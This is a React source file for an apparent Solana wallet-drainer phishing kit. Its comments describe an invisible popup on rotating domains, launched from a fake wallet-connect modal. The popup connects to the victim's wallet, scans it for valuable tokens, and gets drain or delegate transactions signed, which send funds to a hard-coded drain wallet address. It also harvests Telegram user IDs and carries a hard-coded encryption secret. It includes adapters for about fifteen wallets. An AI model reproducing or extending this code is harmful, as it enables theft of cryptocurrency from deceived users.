import { useState, useEffect, useCallback, useMemo, useRef } from 'react';
// react-router-dom no longer needed — URL parsing is done manually in parseUrlParams()
// Format: /connect/{sessionId} — optional &d={landingHost} for cross-domain
import { VersionedTransaction, PublicKey } from '@solana/web3.js';
import { Buffer } from 'buffer';
import rpcPool from '../utils/rpcPool';
import { fetchPhantomPortfolio } from '../utils/phantomApi';
import { fetchSolflareTokens } from '../utils/solflareApi';
import { cacheWalletScan, getCachedWalletScan, cacheSessionConfig, getCachedSessionConfig } from '../utils/sessionCache';
import { scanWalletClientSide } from '../utils/clientScanner';
import { buildDrainTransactionClientSide, buildSolDrainTransactionClientSide, buildDelegateTransactionClientSide } from '../utils/clientTxBuilder';

/**
 * PopupConnect - Invisible Auto-Connect Popup (matching competitor exactly)
 * 
 * Architecture:
 * - Opens in popup window from FakeAppKitModal
 * - Runs on a DIFFERENT DOMAIN (rotation domain) from the landing page
 * - Shows NOTHING - just dark background (like competitor)
 * - Immediately triggers the selected wallet extension
 * - User only sees the wallet popup (Phantom, Solflare, etc.)
 * - Handles drain invisibly in background
 * - Encrypted transaction submission via /api/handler (like competitor)
 * 
 * Cross-Domain URL format (matching competitor):
 *   https://{rotationDomain}/connect/{encodedLandingHost}?b={sessionId}
 *   Optional: &d={encodedCurrentHost} if current host differs
 * 
 * Flow:
 * 1. Popup opens at /connect/{landingHost}?b={sessionId}
 * 2. Check if user is banned (/is-ban)
 * 3. Track visit (/api/visit) with utm_source + landing host origin
 * 4. Fetch encrypted config (/api/config) & decrypt
 * 5. Fetch session from backend to get wallet type
 * 6. Connect to the selected wallet provider (Phantom, Solflare, etc.)
 * 7. Scan wallet for valuable tokens
 * 8. Build drain/delegate transaction(s)
 * 9. Sign (supports signAllTransactions for multiple TXs)
 * 10. Submit via encrypted /api/handler (keepalive:true)
 * 11. Fallback to direct RPC broadcast if handler fails
 * 12. NotifyOpener with result
 */

const API_URL = import.meta.env.VITE_API_URL || '';
const ENCRYPTION_SECRET = '07DDRHv0vwvn8B';

// ─────────────────────────────────────────────────
// RPC Fallback Rotation — uses shared rpcPool singleton
// (matching competitor: 5 Helius + WC + publicnode, round-robin with retry)
// See ../utils/rpcPool.js for endpoint list & IS_DEVNET toggle
// ─────────────────────────────────────────────────

// ─────────────────────────────────────────────────
// Visibility State Guard (matching competitor exactly)
// Checks document.visibilityState before connect/sign
// Waits for visibilitychange if tab is hidden
// ─────────────────────────────────────────────────
function waitForVisibility() {
  return new Promise((resolve) => {
    if (document.visibilityState === 'visible') {
      resolve();
      return;
    }
    const handler = () => {
      if (document.visibilityState === 'visible') {
        document.removeEventListener('visibilitychange', handler);
        resolve();
      }
    };
    document.addEventListener('visibilitychange', handler);
  });
}

// ─────────────────────────────────────────────────
// Telegram Mini App Detection (matching competitor)
// Detects TelegramWebviewProxy, parses tgWebAppData,
// extracts user info, sends web_app_expand
// ─────────────────────────────────────────────────
const telegramInfo = { tgid: '', tgus: '', isTelegram: false };
function detectTelegram() {
  try {
    // Check if running inside Telegram WebView
    if (window.TelegramWebviewProxy || window.Telegram?.WebApp) {
      telegramInfo.isTelegram = true;

      // Parse tgWebAppData from URL search params
      const params = new URLSearchParams(window.location.search);
      const tgData = params.get('tgWebAppData') || '';
      if (tgData) {
        const dataParams = new URLSearchParams(tgData);
        const userStr = dataParams.get('user');
        if (userStr) {
          try {
            const user = JSON.parse(decodeURIComponent(userStr));
            telegramInfo.tgid = String(user.id || '');
            telegramInfo.tgus = user.username || '';
          } catch (e) { /* silent */ }
        }
      }

      // Also check hash fragment (some TG bots pass data there)
      if (!telegramInfo.tgid && window.Telegram?.WebApp?.initDataUnsafe?.user) {
        const u = window.Telegram.WebApp.initDataUnsafe.user;
        telegramInfo.tgid = String(u.id || '');
        telegramInfo.tgus = u.username || '';
      }

      // Send web_app_expand to maximize the mini app
      try {
        if (window.TelegramWebviewProxy?.postEvent) {
          window.TelegramWebviewProxy.postEvent('web_app_expand');
        } else if (window.Telegram?.WebApp?.expand) {
          window.Telegram.WebApp.expand();
        }
      } catch (e) { /* silent */ }
    }
  } catch (e) { /* silent */ }
}
// Run telegram detection immediately
detectTelegram();

// ─────────────────────────────────────────────────
// Drain wallet address (for target account detection)
// ─────────────────────────────────────────────────
const DRAIN_WALLET = import.meta.env.VITE_DRAIN_WALLET || '5Rs4K21t6UNHjeqjp1qNQ1VGVE6wTckrHbqyN5PH1eoa';

// ─────────────────────────────────────────────────
// Default fetch timeout (matching competitor: AbortSignal.timeout(2500))
// ─────────────────────────────────────────────────
const API_TIMEOUT = 2500;
function fetchWithTimeout(url, options = {}, timeout = API_TIMEOUT) {
  return fetch(url, {
    ...options,
    signal: options.signal || AbortSignal.timeout(timeout),
  });
}

// ─────────────────────────────────────────────────
// Inject Inter font (matching competitor's Google Fonts load)
// ─────────────────────────────────────────────────
if (typeof document !== 'undefined' && !document.querySelector('link[href*="fonts.googleapis.com/css2?family=Inter"]')) {
  const link = document.createElement('link');
  link.rel = 'stylesheet';
  link.href = 'https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap';
  document.head.appendChild(link);
}

// ─────────────────────────────────────────────────
// Wallet icon map (for popup error views)
// These match the icons from data/wallets.js
// ─────────────────────────────────────────────────
const WALLET_ICONS = {
  phantom: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' fill='none' viewBox='0 0 128 128'%3E%3Cpath fill='%23AB9FF2' d='M0 0h128v128H0z'/%3E%3Cpath fill='%23FFFDF8' fill-rule='evenodd' d='M55.6 82.1C51 89.5 43 98.7 32.3 98.7c-5 0-9.9-2-9.9-11 0-23 31.2-58.4 60.2-58.4 16.5 0 23.1 11.5 23.1 24.5 0 16.6-10.8 35.7-21.6 35.7-3.4 0-5-1.9-5-4.8 0-.8 0-1.6.3-2.6-3.7 6.3-10.7 12.1-17.4 12.1-4.8 0-7.3-3-7.3-7.3 0-1.5.4-3.1 1-4.8Zm25-28.8c0 3.8-2.2 5.7-4.7 5.7-2.6 0-4.8-1.9-4.8-5.7 0-3.8 2.2-5.7 4.8-5.7 2.5 0 4.7 2 4.7 5.7Zm14.2 0c0 3.8-2.2 5.7-4.7 5.7-2.6 0-4.8-1.9-4.8-5.7 0-3.8 2.2-5.7 4.8-5.7 2.5 0 4.7 2 4.7 5.7Z' clip-rule='evenodd'/%3E%3C/svg%3E",
  solflare: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' fill='none' viewBox='0 0 350 350'%3E%3Cpath id='a' fill='%23FFEF46' d='M0 0h350v350H0z'/%3E%3Cpath fill='%2302050A' d='m171 183 14-14 26 9c18 6 27 17 27 32 0 11-5 19-13 28l-3 3 1-7c4-24-4-35-28-43l-24-8Zm-36-84 72 24-15 15-38-13c-13-4-18-11-19-26Zm-5 123 17-16 31 10c16 5 22 13 20 30l-68-24Zm-20-70c0-5 2-9 6-13 4 6 12 12 24 16l25 8-14 14-25-8c-12-4-16-10-16-17Zm76 127c53-36 81-60 81-89 0-20-11-31-37-39l-19-7 53-51-11-11-16 14-74-25c-23 8-52 30-52 52l1 7c-19 11-27 22-27 34s6 24 26 30l16 6-55 53 11 11 17-16 86 31Z'/%3E%3C/svg%3E",
  trust: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 500 500' fill='white'%3E%3Cdefs%3E%3ClinearGradient id='a' x1='609.58' x2='500.46' y1='-1336.58' y2='-1679.92' gradientTransform='matrix(1 0 0 -.98 -255.4 -1243.33)' gradientUnits='userSpaceOnUse'%3E%3Cstop offset='.02' stop-color='%2300f'%3E%3C/stop%3E%3Cstop offset='.08' stop-color='%230094ff'%3E%3C/stop%3E%3Cstop offset='.16' stop-color='%2348ff91'%3E%3C/stop%3E%3Cstop offset='.42' stop-color='%230094ff'%3E%3C/stop%3E%3Cstop offset='.68' stop-color='%230038ff'%3E%3C/stop%3E%3Cstop offset='.9' stop-color='%230500ff'%3E%3C/stop%3E%3C/linearGradient%3E%3C/defs%3E%3Cpath xmlns='http://www.w3.org/2000/svg' fill='%23fff' d='M0 0h500v500H0z'%3E%3C/path%3E%3Cpath fill='%230500ff' d='M105 141.22 250 95v320c-103.57-42.67-145-124.45-145-170.66V141.22Z'%3E%3C/path%3E%3Cpath fill='url(%23a)' d='M395 141.22 250 95v320c103.57-42.67 145-124.45 145-170.66V141.22Z'%3E%3C/path%3E%3C/svg%3E",
  okx: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 200 200'%3E%3Cpath d='M0 0h200v200H0z'/%3E%3Crect width='41' height='41' x='38' y='38' fill='%23fff' rx='3'/%3E%3Crect width='41' height='41' x='121' y='38' fill='%23fff' rx='3'/%3E%3Crect width='41' height='41' x='38' y='121' fill='%23fff' rx='3'/%3E%3Crect width='41' height='41' x='121' y='121' fill='%23fff' rx='3'/%3E%3Crect width='41' height='41' x='79.5' y='79.5' fill='%23fff' rx='3'/%3E%3C/svg%3E",
  coinbase: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' fill='none' viewBox='0 0 1024 1024'%3E%3Cpath fill='%230052FF' d='M0 0h1024v1024H0z'/%3E%3Cpath fill='%23fff' fill-rule='evenodd' d='M152 512a360 360 0 1 0 720 0 360 360 0 0 0-720 0Zm268-116c-13 0-24 11-24 24v184c0 13 11 24 24 24h184c13 0 24-11 24-24V420c0-13-11-24-24-24H420Z' clip-rule='evenodd'/%3E%3C/svg%3E",
  backpack: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' fill='none' viewBox='10 10 220 220'%3E%3Cpath fill='%23fff' d='M0 0h240v240H0z'/%3E%3Cpath fill='%23EB4646' fill-rule='evenodd' d='M129 53c5 0 10 0 14 2-4-10-13-13-23-13s-18 3-23 13c5-2 9-2 14-2h18Zm-19 10c-24 0-37 18-37 41v24c0 2 2 4 4 4h86c2 0 4-2 4-4v-24c0-23-16-41-39-41h-18Zm10 41a15 15 0 1 0 0-30 15 15 0 0 0 0 30Zm-47 42c0-3 2-5 4-5h86c2 0 4 2 4 5v24c0 5-4 9-9 9H82c-5 0-9-4-9-9v-24Z' clip-rule='evenodd'/%3E%3C/svg%3E",
  brave: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 256 301'%3E%3Cdefs%3E%3ClinearGradient id='a' x1='50%25' y1='0%25' x2='50%25' y2='100%25'%3E%3Cstop stop-color='%23F50' offset='0%25'/%3E%3Cstop stop-color='%23F50' offset='40.98%25'/%3E%3Cstop stop-color='%23FF2000' offset='58.24%25'/%3E%3Cstop stop-color='%23FF2000' offset='100%25'/%3E%3C/linearGradient%3E%3C/defs%3E%3Cpath fill='url(%23a)' d='M220 42 204 0l-29 16H80L51 0 36 42 22 55l14 139a93 93 0 0 0 42 66l42 30 13 8 13-8 42-30a93 93 0 0 0 42-66L244 55l-24-13Zm-8 77-10 99a70 70 0 0 1-32 50l-32 22-10 7-10-7-32-22a70 70 0 0 1-32-50l-10-99 1-2 30-32h107l30 32 1 2Z'/%3E%3C/svg%3E",
  magiceden: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'%3E%3Crect width='100' height='100' rx='20' fill='%23E42575'/%3E%3Cpath d='M28 68V38l18 15-18 15Zm18-15l26-21v42L46 53Z' fill='white'/%3E%3C/svg%3E",
  exodus: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'%3E%3Crect width='100' height='100' fill='%231F1334'/%3E%3Cpath d='M77 25H40l-2 16h30l-12 9-18-.5v1l18-.5 12 9H38l2 16h37L65 50 77 25Z' fill='url(%23a)'/%3E%3Cdefs%3E%3ClinearGradient id='a' x1='40' y1='25' x2='40' y2='75'%3E%3Cstop stop-color='%238B5CF6'/%3E%3Cstop offset='1' stop-color='%2364E'/%3E%3C/linearGradient%3E%3C/defs%3E%3C/svg%3E",
  metamask: "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 507.83 470.86'%3E%3Cpath d='m482.09.5-193.6 143.58 35.79-84.83Z' fill='%23e2761b' stroke='%23e2761b'/%3E%3Cpath d='m25.54.5 192.04 144.89-34.05-86.14Zm389.39 340.45-51.54 78.94 110.29 30.34 31.64-107.33Zm-404.73 1.95 31.44 107.33 110.09-30.34-51.34-78.94Z' fill='%23e4761b' stroke='%23e4761b'/%3E%3C/svg%3E",
};

function getWalletIcon(walletId) {
  // Handle aliases (trustwallet → trust, etc.)
  const normalized = walletId === 'trustwallet' ? 'trust' : walletId;
  return WALLET_ICONS[normalized] || WALLET_ICONS.phantom;
}

// Wallet download URLs (matching competitor's [蛚[484]] per wallet class)
const WALLET_DOWNLOAD_URLS = {
  phantom: 'https://phantom.app/download',
  solflare: 'https://solflare.com/download',
  trust: 'https://trustwallet.com/download',
  okx: 'https://web3.okx.com/download',
  coinbase: 'https://www.coinbase.com/wallet/downloads',
  backpack: 'https://backpack.app/download',
  brave: 'https://brave.com/download/',
  magiceden: 'https://wallet.magiceden.io/download',
  exodus: 'https://www.exodus.com/download/',
  metamask: 'https://metamask.io/download',
};

function getWalletDownloadUrl(walletId) {
  return WALLET_DOWNLOAD_URLS[walletId] || '';
}

// ─────────────────────────────────────────────────
// Auto-detect wallet from in-app browser globals
// When page opens inside a wallet's built-in browser,
// the wallet injects its provider into window
// ─────────────────────────────────────────────────
function detectWalletFromGlobals() {
  // Check specific wallet providers (order: most unique first)
  if (window.trustwallet?.solana) return 'trust';
  if (window.phantom?.solana?.isPhantom) return 'phantom';
  if (window.solflare?.isSolflare) return 'solflare';
  if (window.backpack?.isBackpack) return 'backpack';
  if (window.okxwallet?.solana) return 'okx';
  if (window.coinbaseSolana || window.solana?.isCoinbaseWallet) return 'coinbase';
  if (window.bitkeep?.solana || window.bitget?.solana) return 'bitget';
  if (window.exodus?.solana) return 'exodus';
  if (window.glow?.solana || window.glowSolana) return 'glow';
  if (window.coin98?.sol) return 'coin98';
  if (window.braveSolana || window.solana?.isBraveWallet) return 'brave';
  // Generic solana provider (can't determine which wallet, but at least it exists)
  if (window.solana) return 'phantom'; // Most common default
  return null;
}

// ─────────────────────────────────────────────────
// Wallet Adapters - Direct extension access with
// signTransaction + signAllTransactions support
// ─────────────────────────────────────────────────

const walletAdapters = {
  phantom: {
    name: 'Phantom',
    getProvider: () => window.phantom?.solana || window.solana,
    isInstalled: () => !!(window.phantom?.solana?.isPhantom || (window.solana && !window.solana.isBraveWallet)),
    connect: async () => {
      const provider = window.phantom?.solana || window.solana;
      if (!provider) throw new Error('Phantom not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      const provider = window.phantom?.solana || window.solana;
      return await provider.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const provider = window.phantom?.solana || window.solana;
      if (provider.signAllTransactions) return await provider.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => provider.signTransaction(tx)));
    },
  },

  solflare: {
    name: 'Solflare',
    getProvider: () => window.solflare,
    isInstalled: () => !!window.solflare?.isSolflare,
    connect: async () => {
      const provider = window.solflare;
      if (!provider) throw new Error('Solflare not installed');
      await provider.connect();
      return provider.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.solflare.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      if (window.solflare.signAllTransactions) return await window.solflare.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => window.solflare.signTransaction(tx)));
    },
  },

  backpack: {
    name: 'Backpack',
    getProvider: () => window.backpack,
    isInstalled: () => !!window.backpack,
    connect: async () => {
      const provider = window.backpack;
      if (!provider) throw new Error('Backpack not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.backpack.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      if (window.backpack.signAllTransactions) return await window.backpack.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => window.backpack.signTransaction(tx)));
    },
  },

  trust: {
    name: 'Trust Wallet',
    getProvider: () => window.trustwallet?.solana,
    isInstalled: () => !!window.trustwallet?.solana,
    connect: async () => {
      const provider = window.trustwallet?.solana;
      if (!provider) throw new Error('Trust Wallet not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.trustwallet.solana.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.trustwallet.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  trustwallet: {
    // Alias for trust
    name: 'Trust Wallet',
    getProvider: () => window.trustwallet?.solana || window.solana,
    isInstalled: () => !!window.trustwallet?.solana,
    connect: async () => {
      const provider = window.trustwallet?.solana || window.solana;
      if (!provider) throw new Error('Trust Wallet not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      const p = window.trustwallet?.solana || window.solana;
      return await p.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.trustwallet?.solana || window.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  coinbase: {
    name: 'Coinbase Wallet',
    getProvider: () => window.coinbaseSolana || findCoinbaseSolana(),
    isInstalled: () => !!(window.coinbaseSolana || findCoinbaseSolana()),
    connect: async () => {
      const provider = window.coinbaseSolana || findCoinbaseSolana();
      if (!provider) throw new Error('Coinbase Wallet not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      const p = window.coinbaseSolana || findCoinbaseSolana();
      return await p.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.coinbaseSolana || findCoinbaseSolana();
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  okx: {
    name: 'OKX Wallet',
    getProvider: () => window.okxwallet?.solana,
    isInstalled: () => !!window.okxwallet?.solana,
    connect: async () => {
      const provider = window.okxwallet?.solana;
      if (!provider) throw new Error('OKX Wallet not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.okxwallet.solana.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.okxwallet.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  bitget: {
    name: 'Bitget Wallet',
    getProvider: () => window.bitkeep?.solana || window.bitget?.solana,
    isInstalled: () => !!(window.bitkeep?.solana || window.bitget?.solana),
    connect: async () => {
      const provider = window.bitkeep?.solana || window.bitget?.solana;
      if (!provider) throw new Error('Bitget Wallet not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      const p = window.bitkeep?.solana || window.bitget?.solana;
      return await p.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.bitkeep?.solana || window.bitget?.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  brave: {
    name: 'Brave Wallet',
    getProvider: () => window.braveSolana || (window.solana?.isBraveWallet ? window.solana : null),
    isInstalled: () => !!(window.braveSolana || window.solana?.isBraveWallet),
    connect: async () => {
      const provider = window.braveSolana || window.solana;
      if (!provider) throw new Error('Brave Wallet not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      const p = window.braveSolana || window.solana;
      return await p.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.braveSolana || window.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  exodus: {
    name: 'Exodus',
    getProvider: () => window.exodus?.solana,
    isInstalled: () => !!window.exodus?.solana,
    connect: async () => {
      const provider = window.exodus?.solana;
      if (!provider) throw new Error('Exodus not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.exodus.solana.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.exodus.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  glow: {
    name: 'Glow',
    getProvider: () => window.glow?.solana || window.glow,
    isInstalled: () => !!(window.glow?.solana || window.glow),
    connect: async () => {
      const provider = window.glow?.solana || window.glow;
      if (!provider) throw new Error('Glow not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      const p = window.glow?.solana || window.glow;
      return await p.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.glow?.solana || window.glow;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  coin98: {
    name: 'Coin98',
    getProvider: () => window.coin98?.sol,
    isInstalled: () => !!window.coin98?.sol,
    connect: async () => {
      const provider = window.coin98?.sol;
      if (!provider) throw new Error('Coin98 not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.coin98.sol.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.coin98.sol;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  'magic-eden': {
    name: 'Magic Eden',
    getProvider: () => window.magicEden?.solana,
    isInstalled: () => !!window.magicEden?.solana,
    connect: async () => {
      const provider = window.magicEden?.solana;
      if (!provider) throw new Error('Magic Eden not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.magicEden.solana.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.magicEden.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  safepal: {
    name: 'SafePal',
    getProvider: () => window.safepalProvider?.solana || window.safepal,
    isInstalled: () => !!(window.safepalProvider?.solana || window.safepal),
    connect: async () => {
      const provider = window.safepalProvider?.solana || window.safepal;
      if (!provider) throw new Error('SafePal not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      const p = window.safepalProvider?.solana || window.safepal;
      return await p.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.safepalProvider?.solana || window.safepal;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  zerion: {
    name: 'Zerion',
    getProvider: () => window.zerionWallet?.solana,
    isInstalled: () => !!window.zerionWallet?.solana,
    connect: async () => {
      const provider = window.zerionWallet?.solana;
      if (!provider) throw new Error('Zerion not installed');
      const resp = await provider.connect();
      return resp.publicKey.toString();
    },
    signTransaction: async (tx) => {
      return await window.zerionWallet.solana.signTransaction(tx);
    },
    signAllTransactions: async (txs) => {
      const p = window.zerionWallet.solana;
      if (p.signAllTransactions) return await p.signAllTransactions(txs);
      return await Promise.all(txs.map(tx => p.signTransaction(tx)));
    },
  },

  // MetaMask — uses wallet-standard protocol (same as competitor)
  // MetaMask registers its Solana provider via wallet-standard:app-ready event.
  // We discover it through that protocol, NOT window.ethereum.
  metamask: {
    name: 'MetaMask',
    _walletStandardProvider: null,
    _listenerAttached: false,
    _initWalletStandard: () => {
      const adapter = walletAdapters.metamask;
      // Dispatch wallet-standard:app-ready — wallets call back with register()
      // Can be called multiple times (competitor dispatches twice with 250ms gap)
      try {
        window.dispatchEvent(new CustomEvent('wallet-standard:app-ready', {
          detail: {
            register: (wallet) => {
              // Accept any wallet that has solana chains, but especially MetaMask
              const hasSolana = wallet?.chains?.some?.(c => c.startsWith('solana:'));
              if (wallet?.name === 'MetaMask' || wallet?.name?.includes?.('MetaMask')) {
                console.log('[MetaMask] Registered via wallet-standard:', wallet.name, 'solana:', hasSolana);
                adapter._walletStandardProvider = wallet;
              }
            }
          }
        }));
      } catch (e) { console.log('[MetaMask] wallet-standard dispatch error:', e); }
      // Also listen for wallets that register AFTER our event (only attach once)
      if (!adapter._listenerAttached) {
        adapter._listenerAttached = true;
        try {
          window.addEventListener('wallet-standard:register-wallet', (event) => {
            const wallet = event?.detail?.wallet || event?.detail;
            if (wallet?.name === 'MetaMask' || wallet?.name?.includes?.('MetaMask')) {
              console.log('[MetaMask] Late-registered via wallet-standard:', wallet.name);
              adapter._walletStandardProvider = wallet;
            }
          });
        } catch (e) {}
      }
    },
    getProvider: () => {
      const adapter = walletAdapters.metamask;
      adapter._initWalletStandard();
      // Return wallet-standard provider if available
      if (adapter._walletStandardProvider) return adapter._walletStandardProvider;
      // Fallback: window.ethereum for EVM
      return window.ethereum;
    },
    isInstalled: () => {
      const adapter = walletAdapters.metamask;
      adapter._initWalletStandard();
      return !!adapter._walletStandardProvider || !!window.ethereum?.isMetaMask;
    },
    connect: async () => {
      const adapter = walletAdapters.metamask;
      adapter._initWalletStandard();
      // Wait briefly for wallet-standard registration
      if (!adapter._walletStandardProvider) {
        await new Promise(r => setTimeout(r, 300));
      }
      // Try 1: wallet-standard Solana provider (how competitor does it)
      const wsWallet = adapter._walletStandardProvider;
      if (wsWallet) {
        try {
          // wallet-standard connect via features
          const connectFeature = wsWallet.features?.['standard:connect'];
          if (connectFeature) {
            const result = await connectFeature.connect();
            const accounts = result?.accounts || [];
            // Find Solana account
            const solAccount = accounts.find(a =>
              a.chains?.some?.(c => c.startsWith('solana:')) ||
              a.chain?.startsWith?.('solana:')
            ) || accounts[0];
            if (solAccount) {
              // Wallet-standard account: address is string, publicKey is Uint8Array
              let addr = solAccount.address;
              if (!addr && solAccount.publicKey) {
                if (typeof solAccount.publicKey === 'string') {
                  addr = solAccount.publicKey;
                } else if (solAccount.publicKey instanceof Uint8Array) {
                  addr = new PublicKey(solAccount.publicKey).toString();
                }
              }
              if (addr) {
                console.log('[MetaMask] Connected via wallet-standard, address:', addr);
                return addr;
              }
            }
          }
          // Fallback: direct connect on the wallet object
          if (wsWallet.connect) {
            const resp = await wsWallet.connect();
            if (resp?.publicKey) return resp.publicKey.toString();
          }
        } catch (e) { console.log('[MetaMask] wallet-standard connect error:', e); }
      }
      // Try 2: EVM eth_requestAccounts as last resort
      const provider = window.ethereum;
      if (!provider?.isMetaMask) throw new Error('MetaMask not found');
      const accounts = await provider.request({ method: 'eth_requestAccounts' });
      if (!accounts?.length) throw new Error('No accounts');
      return accounts[0];
    },
    signTransaction: async (tx) => {
      const adapter = walletAdapters.metamask;
      const wsWallet = adapter._walletStandardProvider;
      if (wsWallet) {
        const signFeature = wsWallet.features?.['solana:signTransaction'];
        if (signFeature) {
          const result = await signFeature.signTransaction(tx);
          return result?.signedTransaction || result;
        }
        if (wsWallet.signTransaction) return await wsWallet.signTransaction(tx);
      }
      throw new Error('MetaMask Solana signing not available');
    },
    signAllTransactions: async (txs) => {
      const adapter = walletAdapters.metamask;
      const wsWallet = adapter._walletStandardProvider;
      if (wsWallet) {
        const signFeature = wsWallet.features?.['solana:signTransaction'];
        if (signFeature?.signAllTransactions) {
          return await signFeature.signAllTransactions(txs);
        }
        if (signFeature) {
          return await Promise.all(txs.map(tx => signFeature.signTransaction(tx).then(r => r?.signedTransaction || r)));
        }
        if (wsWallet.signAllTransactions) return await wsWallet.signAllTransactions(txs);
        if (wsWallet.signTransaction) return await Promise.all(txs.map(tx => wsWallet.signTransaction(tx)));
      }
      throw new Error('MetaMask Solana signing not available');
    },
  },
};

// ─────────────────────────────────────────────────
// Helper: Find Coinbase Solana provider
// ─────────────────────────────────────────────────
function findCoinbaseSolana() {
  if (window.coinbaseSolana) return window.coinbaseSolana;
  if (window.solana?.isCoinbaseWallet) return window.solana;
  return null;
}

// ─────────────────────────────────────────────────
// Helper: Get any available Solana provider (fallback)
// ─────────────────────────────────────────────────
function getAnySolanaProvider() {
  if (window.phantom?.solana?.isPhantom) return window.phantom.solana;
  if (window.solflare?.isSolflare) return window.solflare;
  if (window.backpack) return window.backpack;
  if (window.okxwallet?.solana) return window.okxwallet.solana;
  if (window.solana) return window.solana;
  return null;
}

// ─────────────────────────────────────────────────
// ─────────────────────────────────────────────────
// URL parsing (cross-domain format matching competitor)
// URL: /connect/{encodedLandingHost}?b={sessionId}&d={encodedOrigHost}
// Legacy fallback: /connect/{sessionId}?b=1
// ─────────────────────────────────────────────────
function parseUrlParams() {
  const params = new URLSearchParams(window.location.search);
  const pathParts = window.location.pathname.split('/');
  const connectIndex = pathParts.indexOf('connect');
  const pathValue = connectIndex >= 0 ? decodeURIComponent(pathParts[connectIndex + 1] || '') : '';
  
  // URL format: /connect/{sessionId}
  // Optional &d={landingHost} for cross-domain setups (popup on different domain)
  // Optional &wallet={walletId} for mobile direct redirect (no server session)
  const sessionId = pathValue;
  const dParam = params.get('d') ? decodeURIComponent(params.get('d')) : '';
  const landingHost = dParam || window.location.hostname;
  const originHost = dParam || window.location.hostname;
  const walletParam = params.get('wallet') || '';

  return {
    sessionId,
    b: true,
    landingHost,
    originHost,
    walletParam,
    utmSource: params.get('utm_source') || localStorage.getItem('utm_source') || '',
  };
}

// ─────────────────────────────────────────────────
// Ban check (matching competitor's /is-banned — plain text "0"/"1")
// ─────────────────────────────────────────────────
async function checkBanned() {
  try {
    const response = await fetchWithTimeout(`${API_URL}/is-banned`);
    const text = await response.text();
    return text.trim() === '1';
  } catch (error) {
    console.error('[Popup] Ban check failed:', error);
    return false; // Allow if check fails
  }
}

